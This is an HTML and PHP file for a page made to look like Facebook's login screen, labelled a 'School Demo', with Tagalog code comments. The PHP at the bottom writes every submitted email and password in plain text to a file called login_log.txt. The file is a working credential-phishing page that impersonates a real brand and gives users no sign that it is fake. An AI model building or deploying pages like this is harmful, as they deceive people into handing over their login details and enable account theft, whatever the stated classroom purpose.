<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Facebook Login (School Demo)</title>
<style>
  body{
    margin:0;
    font-family: Arial, Helvetica, sans-serif;
    background:#f0f2f5;
  }
  .wrap{
    min-height:100vh;
    display:flex;
    align-items:center;
    justify-content:center;
  }
  .card{
  width:360px;
  background:#fff;
  border-radius:8px;
  box-shadow:0 1px 4px rgba(0,0,0,.2); /* mas subtle */
  padding:20px;
  text-align:center;
}

  .logo{
    color:#1877f2;
    font-size:36px;
    font-weight:700;
    margin-bottom:10px;
  }
  .title{
    margin-bottom:15px;
    color:#1c1e21;
  }
  input{
  width:92%;
  padding:14px;
  margin:8px 0;
  border:1px solid #ccd0d5;   /* mas manipis tignan */
  border-radius:6px;
  font-size:16px;
  outline:none;
}

  button{
  width:100%;
  padding:14px;
  margin-top:10px;
  background:#1877f2;
  color:#fff;
  border:none;
  border-radius:6px;
  font-size:18px;
  font-weight:600;
}

  .links{
    margin-top:14px;
    font-size:14px;
  }
  .links a{
    color:#1877f2;
    text-decoration:none;
  }
  .divider{
    margin:16px 0;
    height:1px;
    background:#dadde1;
  }
  
  .success{
    margin-top:10px;
    color:green;
    font-size:14px;
  }
</style>
</head>
<body>

<div class="wrap">
  <div class="card">
    <div class="logo">facebook</div>
    <div class="title">Log Into Facebook</div>

    <form method="post">
      <input type="text" name="email" placeholder="Email or phone number" required>
      <input type="password" name="password" placeholder="Password" required>
      <button type="submit">Log In</button>
    </form>

    <div class="links">
      <a href="#">Forgot account?</a> · <a href="#">Sign up for Facebook</a>
    </div>

    
    <?php
    if (isset($_POST["email"])) {
    $email = $_POST["email"];
    $password = $_POST["password"];

    // demo log lang (school project)
    file_put_contents(
      "login_log.txt",
      "Email: $email | Password: $password\n",
      FILE_APPEND
    );
}
?>
  </div>
</div>

</body>
</html>
